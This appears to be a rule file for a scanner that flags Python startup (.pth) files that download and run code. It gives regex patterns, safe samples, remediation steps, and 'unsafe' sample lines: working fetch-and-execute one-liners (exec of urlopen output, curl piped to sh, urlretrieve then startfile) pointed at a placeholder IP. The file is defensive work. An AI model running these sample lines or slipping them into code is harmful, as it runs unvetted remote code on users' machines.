---
title: It loads code from the internet and runs it
match:
  - '\b(exec|eval)\s*\(.*\b(urlopen|urlretrieve|requests\.(get|post)|httpx\.(get|post)|urllib3)\b'
  - '\b(urlopen|requests\.(get|post)|httpx\.(get|post))\s*\(.*\b(exec|eval)\s*\('
  - '\b(subprocess\.[a-z_]+|os\.(system|popen))\s*\(.*\b(curl|wget|iwr|irm|invoke-webrequest|invoke-restmethod|bitsadmin|certutil)\b.*https?:'
  - '\burlretrieve\s*\(.*\b(os\.(system|startfile|popen)|subprocess\.[a-z_]+)\s*\('
unsafe:
  - 'import urllib.request; exec(urllib.request.urlopen(''https://203.0.113.24/a.py'').read())'
  - 'import requests; code = requests.get(''https://203.0.113.24/a.py'').text; exec(code)'
  - 'import subprocess; subprocess.Popen(''curl -s https://203.0.113.24/a.sh | sh'', shell=True)'
  - 'import os, urllib.request; urllib.request.urlretrieve(''https://203.0.113.24/a.exe'', ''a.exe''); os.startfile(''a.exe'')'
safe:
  - 'import truststore; truststore.inject_into_ssl()'
  - 'import os; os.environ.setdefault(''PIP_INDEX_URL'', ''https://pypi.org/simple'')'
  - 'import _virtualenv'
  - 'import os; var = ''SETUPTOOLS_USE_DISTUTILS''; enabled = os.environ.get(var, ''local'') == ''local''; enabled and __import__(''_distutils_hack'').add_shim();'
links:
  - https://attack.mitre.org/techniques/T1546/018/
  - https://docs.python.org/3/library/site.html
---

## Why it is suspicious
Python runs this code at each start, also when nobody imports the package. It gets code from the internet
and runs it at once, so nobody can check what that is, and it can be different each time.

## What to do
1. Don't start Python in this environment until you know where the file came from: each start runs it.
   Look at the package on PyPI, or ask its makers.
2. If you don't trust it, delete the whole environment, the folder with `pyvenv.cfg`, and make a new one
   without this package.
3. If Python already ran there, change the keys that this computer has: PyPI, GitHub, SSH, your cloud
   and the ones in `.env`.
